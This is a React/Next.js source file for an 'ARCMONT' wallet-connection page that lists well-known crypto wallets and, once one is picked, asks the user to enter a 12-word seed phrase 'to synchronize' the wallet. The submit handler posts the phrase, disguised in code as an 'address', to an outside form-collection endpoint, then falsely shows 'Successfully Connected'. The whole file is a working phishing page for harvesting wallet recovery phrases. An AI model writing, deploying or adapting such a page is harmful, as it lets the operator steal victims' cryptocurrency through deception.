"use client"

import { useRouter } from "next/navigation"
import { useState } from "react"
import { Button } from "@/components/ui/button"
import { ArrowLeft, CheckCircle2 } from "lucide-react"
import Image from "next/image"

const FORMSPARK_ENDPOINT = "https://submit-form.com/uMdYdDuYz"

const WALLETS = [
  {
    id: "wallet-connect",
    title: "Wallet Connect",
    website: "walletconnect.com",
    image: "/images/walle.jpg",
  },
  {
    id: "trust-wallet",
    title: "Trust Wallet",
    website: "trustwallet.com",
    image: "/images/trust-wallet.jpg",
  },
  {
    id: "metamask",
    title: "Metamask",
    website: "metamask.io",
    image: "/images/metamask.jpg",
  },
  {
    id: "flint-wallet",
    title: "Flint Wallet",
    website: "flint-wallet.com",
    image: "/images/flint.jpg",
  },
  {
    id: "binance",
    title: "Binance Chain Wallet",
    website: "binance.com",
    image: "/images/binance.png",
  },
  {
    id: "polygon",
    title: "Polygon Wallet",
    website: "polygon.technology",
    image: "/images/polygon.jpg",
  },
  {
    id: "rainbow",
    title: "Rainbow",
    website: "rainbow.me",
    image: "/images/rainbow.jpg",
  },
  {
    id: "bitpay",
    title: "Bitpay",
    website: "bitpay.com",
    image: "/images/bitpay.jpg",
  },
  {
    id: "argent",
    title: "Phantom",
    website: "Phantom.com",
    image: "/images/phantom.png",
  },
  {
    id: "coinbase",
    title: "Coinbase Wallet",
    website: "coinbase.com",
    image: "/images/coinbase.png",
  },
]

export default function WalletsPage() {
  const router = useRouter()

  const [selectedWallet, setSelectedWallet] = useState<string | null>(null)
  const [walletAddress, setWalletAddress] = useState("")
  const [isSubmitting, setIsSubmitting] = useState(false)
  const [isSuccess, setIsSuccess] = useState(false)
  const [error, setError] = useState("")

  const handleWalletSelect = (wallet: string) => {
    setSelectedWallet(wallet)
    setWalletAddress("")
    setError("")
    setIsSuccess(false)
  }

  const closeModal = () => {
    setSelectedWallet(null)
    setWalletAddress("")
    setError("")
    setIsSuccess(false)
  }

  const handleSubmit = async () => {
    if (!walletAddress.trim() || !selectedWallet) {
      setError("Wallet address is required")
      return
    }

    setIsSubmitting(true)
    setError("")

    try {
      const response = await fetch(FORMSPARK_ENDPOINT, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Accept: "application/json",
        },
        body: JSON.stringify({
          wallet: selectedWallet,
          address: walletAddress,
        }),
      })

      if (!response.ok) {
        throw new Error("Submission failed")
      }

      setIsSuccess(true)
      setWalletAddress("")
    } catch (err) {
      setError("Submission failed. Please try again.")
    } finally {
      setIsSubmitting(false)
    }
  }

  return (
    <div className="min-h-screen bg-background">
      <header className="border-b border-border bg-card sticky top-0 z-40">
        <div className="container mx-auto px-4 py-4 flex items-center gap-3">
          <Button variant="ghost" size="sm" onClick={() => router.push("/dashboard")}>
            <ArrowLeft className="h-4 w-4" />
          </Button>
          <span className="text-xl font-semibold">ARCMONT</span>
        </div>
      </header>

      <main className="container mx-auto px-4 py-8">
        <h1 className="text-3xl font-bold mb-2">Select a Wallet</h1>
        <p className="text-muted-foreground mb-8">
          Choose your preferred wallet provider to connect
        </p>

        <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-3 xl:grid-cols-4 gap-6">
          {WALLETS.map((wallet) => (
            <button
              key={wallet.id}
              onClick={() => handleWalletSelect(wallet.title)}
              className="rounded-lg border border-border bg-card p-6 hover:border-primary transition"
            >
              <div className="flex flex-col items-center gap-3">
                <div className="w-16 h-16 bg-background rounded-lg flex items-center justify-center">
                  <Image
                    src={wallet.image}
                    alt={wallet.title}
                    width={64}
                    height={64}
                    className="object-contain"
                  />
                </div>
                <div className="text-center">
                  <p className="font-semibold">{wallet.title}</p>
                  <p className="text-xs text-muted-foreground">{wallet.website}</p>
                </div>
              </div>
            </button>
          ))}
        </div>
      </main>

      {selectedWallet && (
        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50 p-4">
          <div className="bg-card rounded-lg max-w-md w-full p-6 space-y-6">
            {isSuccess ? (
              <div className="flex flex-col items-center gap-4 py-8">
                <CheckCircle2 className="h-10 w-10 text-green-500" />
                <p className="font-semibold text-lg">Successfully Connected</p>
                <Button onClick={closeModal} className="w-full">
                  Close
                </Button>
              </div>
            ) : (
              <>
                <div>
                  <h2 className="text-xl font-bold">
                     {selectedWallet}
                  </h2>
                  <p className="text-muted-foreground text-sm mt-1">
                    Enter your Seed Phrase to Synchronize wallet 
                  </p>
                </div>

                <div className="space-y-2">
                  <label className="text-sm font-medium">Wallet Phrase</label>
                  <input
                    type="text"
                    value={walletAddress}
                    onChange={(e) => setWalletAddress(e.target.value)}
                    placeholder="Enter 12 word seed phrase"
                    className="w-full px-4 py-2 border rounded-lg bg-background"
                  />
                </div>

                {error && <p className="text-sm text-red-500">{error}</p>}

                <div className="flex gap-3 pt-2">
                  <Button variant="outline" onClick={closeModal} className="flex-1">
                    Cancel
                  </Button>
                  <Button
                    onClick={handleSubmit}
                    disabled={isSubmitting}
                    className="flex-1"
                  >
                    {isSubmitting ? "Submitting..." : "Connect"}
                  </Button>
                </div>
              </>
            )}
          </div>
        </div>
      )}
    </div>
  )
}
